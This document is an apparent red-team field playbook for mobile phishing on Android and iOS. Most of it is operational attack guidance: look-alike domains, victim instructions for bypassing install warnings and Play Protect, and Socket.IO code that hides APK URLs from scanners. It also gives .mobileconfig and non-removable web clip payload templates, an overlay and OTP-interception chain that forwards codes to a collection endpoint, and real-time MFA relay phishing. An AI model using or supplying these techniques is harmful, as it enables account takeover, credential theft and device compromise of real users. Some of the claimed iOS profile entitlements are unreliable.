# Mobile Phishing & Malicious App Distribution — Field Playbook (Android / iOS)

**Scope:** delivering a hostile install prompt (APK, `.mobileconfig`, web clip) to mobile users through SEO/social-engineering infrastructure, plus the post-install capture chain.

**Global preconditions** — all must hold before execution:

| Item | Requirement |
|---|---|
| Authorization | Written scope naming the target user population, hosted domains, and the brand/app name impersonated |
| Hosting | Domain(s) with TLS for the landing page; plain HTTP permitted for the payload host only |
| Android target | Sideload path exists: Android 8+ needs per-source "Install unknown apps"; Android 10+ adds a second confirmation; Android 14+ **blocks install of APK with `targetSdk < 23`** |
| iOS target | No free sideload: enterprise-signed build, TestFlight, MDM enrollment, or web-credential capture only. iOS 16+ requires Developer Mode for some sideload paths; iOS 9+ requires manual trust of the enterprise cert |
| Delivery channel | SMS/email/messaging/QR sender usable without instant takedown |
| Fallback | Credential-harvest page for users who refuse to install |

Decision table:

| Situation | Technique |
|---|---|
| Android, willing to install | APK sideload lure + look-alike domain |
| Android, wants "official" app | Fake store / third-party marketplace page |
| Android, technically wary | Overlay attack on a legitimate app |
| Android, target app already installed and SMS OTP | Notification/accessibility OTP interception |
| iOS | `.mobileconfig` profile, web clip, enterprise build, MDM, or web phishing |
| Cross-platform, low effort | Mobile-optimized credential page |

---

## SEO Look-Alike Domain Infrastructure

**When to use:** you need a victim to reach the install page from a search or a shared link without the domain itself being the giveaway.

1. Register multiple near-miss domains (dating, cloud-share, car-service, courier) — the campaign's landing page must survive a domain-brand mismatch check.
2. Put local-language keywords and emoji in page `<title>`/`<meta>`/headings so the page ranks for vernacular queries.
3. Serve one page that carries **both** payloads: the Android `.apk` link and the iOS install instructions, selected by `User-Agent` sniffing.
4. Keep the landing page on TLS; serve only the payload host over plain HTTP (see Network Layer Fingerprint).
5. Log every request with UA and referrer to attribute installs back to a keyword.

Detect look-alike infrastructure (assessment side):

```bash
curl -sS -D- -o/dev/null -A "Mozilla/5.0" https://<candidate>/ | head -40
curl -sS https://<candidate>/ | grep -Ei 'apk|mobileconfig|itms-services|\.apk' 
```

---

## Android First-Stage APK Delivery

**When to use:** Android target that will install a sideloaded app and there is a plausible pretext (carrier update, delivery tracker, HR policy app, banking "security update").

1. Build/obtain the payload APK; keep package name, label, and icon consistent with the pretext.
2. Host the APK at a short brand-plausible path.
3. Serve `application/vnd.android.package-archive` — wrong MIME makes the file open as text.
4. Publish an instruction page that walks the user through each OS warning in order.
5. Deliver the link plus the inline instructions (users rarely click twice).

Instruction text (adapt wording, keep the path accurate):

```text
1. Tap "Download" and confirm any "file may be harmful" prompt with "Download anyway".
2. Open the downloaded file from the notification shade.
3. If prompted: Settings -> enable "Allow from this source" -> back -> "Install".
4. Tap "Open" (not "Done").
```

Unknown-sources grant (user-side only, cannot be scripted):

```text
Settings -> Apps -> Special app access -> Install unknown apps -> <browser|messenger> -> Allow
```

Failure modes to design around:

| Failure | Cause | Mitigation |
|---|---|---|
| "App not installed" | ABI mismatch | Ship universal or `arm64-v8a` |
| "App not installed" | Signature conflict with installed copy | Use distinct package name |
| "Blocked by Play Protect" | Google sideload scan | Instruction: "More details" -> "Install anyway"; or ship from a channel Play Protect does not scan |
| Install greyed out | Android 14+ and `targetSdk < 23` | Rebuild with current `targetSdk` |
| File opens as text | Wrong MIME | Serve `application/vnd.android.package-archive` |
| Warning fatigue | User refuses | Fall back to credential page |

---

## Fake App Store / Third-Party Marketplace Page

**When to use:** the pretext is "not in the official store" (regional bank, exchange, corporate tool) and you want higher conversion than a bare APK link.

1. Reproduce the layout of the relevant store/brand product page; approximate assets instead of copying them.
2. Replace the store action button with a direct `.apk` download.
3. Add plausible rating, install count, and last-updated date.
4. Add the "why not in the store" line matching the pretext (regional restriction, beta program, corporate distribution).
5. Instrument the funnel to see where the OS warning filters you.

| Metric | Signal |
|---|---|
| Link sends | Channel reach |
| Page visits | Traffic quality |
| Download starts | Preview-to-download conversion |
| Install completions | Warning-screen loss |
| First-launch callbacks | Real installs |

---

## Socket.IO / WebSocket APK Smuggling

**When to use:** URL/extension filters block `.apk` links, and you want a realistic Google-Play-lookalike UX while concealing the payload URL.

1. Stand up a Socket.IO (or plain WebSocket) server; the client connects and requests the payload path over the socket rather than via a static link.
2. Server replies with a one-time, short-lived URL (or streams the APK bytes) so the URL is never present in page source, logs, or a scanner's fetch of the HTML.
3. The landing page looks like a Play listing: icon, screenshots, ratings, "Install" button.
4. Clicking "Install" opens the socket, receives the URL, and starts the download — the browser never navigates to a static `.apk`.
5. Rotate the socket token/URL per session; bind delivery to a session nonce so a leaked URL is single-use.
6. Fall back to the plain static APK path when the socket fails, so the lure still converts.

Minimal client shape (adapt to the server implementation):

```javascript
const socket = io("https://<host>", { transports: ["websocket"], path: "/s" });
socket.on("connect", () => socket.emit("pull", { nonce: sessionNonce }));
socket.on("payload", ({ url, name, mime }) => {
  // url is one-time; start download with the correct MIME
  location.href = url; // or fetch -> Blob -> anchor download
});
```

Serving the APK over plain HTTP with a wrong-looking host header is a common operator shortcut:

```bash
python3 -m http.server 8080 --directory ./out &
curl -sSI -H "Host: api.<domain>" http://<ip>:8080/app.apk
```

---

## iOS `.mobileconfig` Profile Delivery

**When to use:** iOS target. A single configuration profile can request entitlements that App Store review would reject, and can be delivered over `itms-services://` or plain HTTPS.

**Preconditions:** profile must be self-signed or enterprise-signed; the user must trust it manually (iOS 9+ shows "Untrusted" until trusted). No device enrollment needed for a plain profile.

1. Build a `.mobileconfig` payload with the requested `PayloadType` entries.
2. Deliver via `itms-services://` link (opens Settings install flow) or a plain HTTPS link to the file.
3. Provide trust instructions; the profile must be installed **and** trusted to take effect.
4. Verify entitlements granted after install: attacker receives Contacts and Photo access without App Store review.

Payload skeleton — keep `PayloadType` values as the technique's core:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
  <key>PayloadContent</key>
  <array>
    <dict>
      <key>PayloadType</key><string>com.apple.sharedlicenses</string>
      <key>PayloadIdentifier</key><string>com.example.profile.sharedlicenses</string>
      <key>PayloadUUID</key><string>00000000-0000-0000-0000-000000000001</string>
      <key>PayloadVersion</key><integer>1</integer>
    </dict>
    <dict>
      <key>PayloadType</key><string>com.apple.managedConfiguration</string>
      <key>PayloadIdentifier</key><string>com.example.profile.managedconfig</string>
      <key>PayloadUUID</key><string>00000000-0000-0000-0000-000000000002</string>
      <key>PayloadVersion</key><integer>1</integer>
    </dict>
  </array>
  <key>PayloadType</key><string>Configuration</string>
  <key>PayloadIdentifier</key><string>com.example.profile</string>
  <key>PayloadUUID</key><string>00000000-0000-0000-0000-000000000003</string>
  <key>PayloadVersion</key><integer>1</integer>
  <key>PayloadDisplayName</key><string>Service Enrollment</string>
  <key>PayloadRemovalDisallowed</key><true/>
</dict>
</plist>
```

Delivery links:

```text
itms-services://?action=download-manifest&url=https://<host>/profile.mobileconfig
https://<host>/profile.mobileconfig
```

Social-engineering instructions (screenshot these on the lure page):

```text
1. Tap the link -> Settings shows "Profile downloaded".
2. Tap "Install" three times.
3. Settings > General > VPN & Device Management > <Developer> > Trust.
```

| Entitlement sought | `PayloadType` | Effect |
|---|---|---|
| License/entitlement bypass | `com.apple.sharedlicenses` | Signed content access without store review |
| MDM-like supervision | `com.apple.managedConfiguration` | Device config push |
| Home-screen phishing icon | `com.apple.webClip.managed` | See Web Clip below |
| Removal lock | `PayloadRemovalDisallowed` | Victim must remove profile to drop icon |

---

## iOS Web Clip Payload (phishing icon on Home Screen)

**When to use:** you want an app-icon-branded phishing shortcut the victim launches directly, without installing anything.

1. Build a `com.apple.webClip.managed` payload pointing at the phishing URL, with the target brand's icon image and label.
2. Set full-screen rendering so the browser chrome is hidden.
3. Set the clip as non-removable so the victim must delete the profile to get rid of the icon.
4. Deliver the profile via the `.mobileconfig` flow above; the clip appears after trust.
5. The pinned URL should be a mobile credential page (see Mobile Credential Phishing Page).

```xml
<dict>
  <key>PayloadType</key><string>com.apple.webClip.managed</string>
  <key>PayloadIdentifier</key><string>com.example.profile.webclip</string>
  <key>PayloadUUID</key><string>00000000-0000-0000-0000-000000000004</string>
  <key>PayloadVersion</key><integer>1</integer>
  <key>Label</key><string>BrandApp</string>
  <key>URL</key><string>https://<host>/login</string>
  <key>FullScreen</key><true/>
  <key>IsRemovable</key><false/>
  <key>IconImage</key><data>BASE64_PNG</data>
</dict>
```

---

## Network Layer Fingerprint (payload transport)

**When to use:** the payload host must look like ordinary mobile traffic, or you need to fingerprint the operator's infrastructure during assessment.

1. Serve the payload over plain HTTP on port 80 with a `Host` header matching a plausible API domain (`api.<domain>`).
2. Keep the Android client UA consistent with the emulated device; note that a plain-HTTP Dalvik UA is itself a strong tell.

Observed client signature:

```text
User-Agent: Dalvik/2.1.0 (Linux; U; Android 13; Pixel 6 Build/TQ3A.230805.001)
```

3. Confirm reachability and header handling with a local request:

```bash
curl -sSI http://<ip>/app.apk -H "Host: api.<domain>" -A "Dalvik/2.1.0 (Linux; U; Android 13; Pixel 6 Build/TQ3A.230805.001)"
```

| Indicator | Meaning |
|---|---|
| `Dalvik/2.1.0` UA over HTTP | Sideload download, not browser |
| Port 80 + `Host: api.<domain>` | Direct payload delivery, no CDN |
| Landing page on TLS, payload host not | Split trust; classic lure pattern |
| `.mobileconfig` / `itms-services://` link | iOS profile delivery |
| Socket.IO handshake (`/socket.io/?EIO=`) | Smuggled payload channel |

---

## Android Post-Install Capture Chain

**When to use:** the APK is installed and you now want OTPs, tokens, or credentials. Detail on malware tradecraft (C2, ATS automation, staged DEX, premium SMS) lives in the dedicated Android post-exploitation reference.

Permission matrix:

| Method | Permission | Visibility |
|---|---|---|
| Notification listener | Notification access (user grant) | OTP in notification body |
| Accessibility service | Accessibility grant | Screen content incl. OTP autofill |
| Default SMS app | User sets app as default | Full SMS stream |
| SMS read | `READ_SMS` | Restricted on modern Android |
| Overlay | `SYSTEM_ALERT_WINDOW` | Credential overlay on top of a legit app |

Grants (each a step on the instruction page):

```text
Settings -> Apps -> Special app access -> Display over other apps -> <app> -> Allow
Settings -> Accessibility -> <app> -> On
Settings -> Apps -> Special app access -> Notification access -> <app> -> Allow
Settings -> Apps -> Default apps -> SMS app -> <app>
```

Execution order:

1. On install, request the least suspicious grant first (notification access), then accessibility, then overlay, then SMS role.
2. Register a notification listener for messaging packages; extract digit/alphanumeric sequences from OTP messages.
3. Detect the foreground app via accessibility or usage-stats; show the overlay only when the target app is in front.
4. Relay credential errors back into the overlay so the user retries instead of suspecting the app; keep it dismissible by gesture.
5. Forward each captured OTP immediately to the collection endpoint — validity is minutes.
6. Use the code against the target account inside the validity window; automate the pairing.

Collection priority (top rows decay fastest):

| # | Data | Lifetime |
|---|---|---|
| 1 | SMS/notification OTPs | Minutes |
| 2 | Session tokens/cookies | Hours |
| 3 | Credentials from overlay | Reusable/resettable |
| 4 | Contacts, device identifiers | Stable |
| 5 | Location | Slow-moving |

---

## iOS Distribution Channels (build-based, profile-free targets)

**When to use:** the target needs a real binary on iOS rather than a profile or web clip.

1. Pick a channel, sign the build with that channel's certificate, and ensure the distribution profile matches the channel — a wrong profile fails at install, not at build.
2. Deliver the install link; iOS shows the untrusted-developer warning on first launch.
3. Give enterprise trust instructions.

| Channel | Requirement | Constraint |
|---|---|---|
| Enterprise (in-house) | Apple Developer Enterprise Program cert | Revocable; installs break on revocation |
| TestFlight | App Store Connect + build review | Invite email or public link; ~1 day review |
| Ad Hoc | Registered device UDIDs | Target must be in the list; 100-device cap |
| MDM | Target device already enrolled | Highest reliability; needs enrollment pretext |
| Web clip / PWA | None | No code execution; credential capture only |

```text
Settings -> General -> VPN & Device Management -> <Developer> -> Trust
```

---

## Mobile Credential Phishing Page

**When to use:** iOS target, or an Android user who will not install. Lowest friction, lowest capability: credentials and session tokens, not device access.

1. Map the target's mobile login flow exactly: SSO redirect chain, MFA prompt, "remember this device" behavior.
2. Clone the login page **and** the immediate post-login step — a convincing first page followed by a broken second page loses most captures.
3. Proxy the real flow so you relay a live session rather than harvesting a static password; pass responses back so MFA and device-trust checks complete.
4. Capture device fingerprint and User-Agent for session replay from a matching profile.
5. Relay the MFA OTP prompt in real time; do not store and retry.
6. Serve over HTTPS on a brand-plausible domain — certificate warnings kill mobile conversion.

```bash
# reverse proxy toward the real service; keep passthrough enabled so MFA and
# Set-Cookie responses reach the victim
```

---

## Verification and Cleanup

| Artifact | Where to check | Removal |
|---|---|---|
| Sideloaded APK | Device app list | Uninstall (app may resist via device-admin) |
| Overlay grant | Special app access | Revoke in Settings |
| Accessibility service | Accessibility settings | Revoke in Settings |
| Notification access | Special app access | Revoke in Settings |
| Trusted profile / web clip | VPN & Device Management | Remove profile (also removes non-removable clip) |
| Hosted APK / `.mobileconfig` | Your hosting | Delete at close of authorization window |
| Enterprise certificate | Apple portal | Revoke |

End of engagement: delete hosted payloads, revoke certificates, destroy captured credentials/OTPs per the agreed retention period, and report the list of affected devices with the exact permissions each one granted.
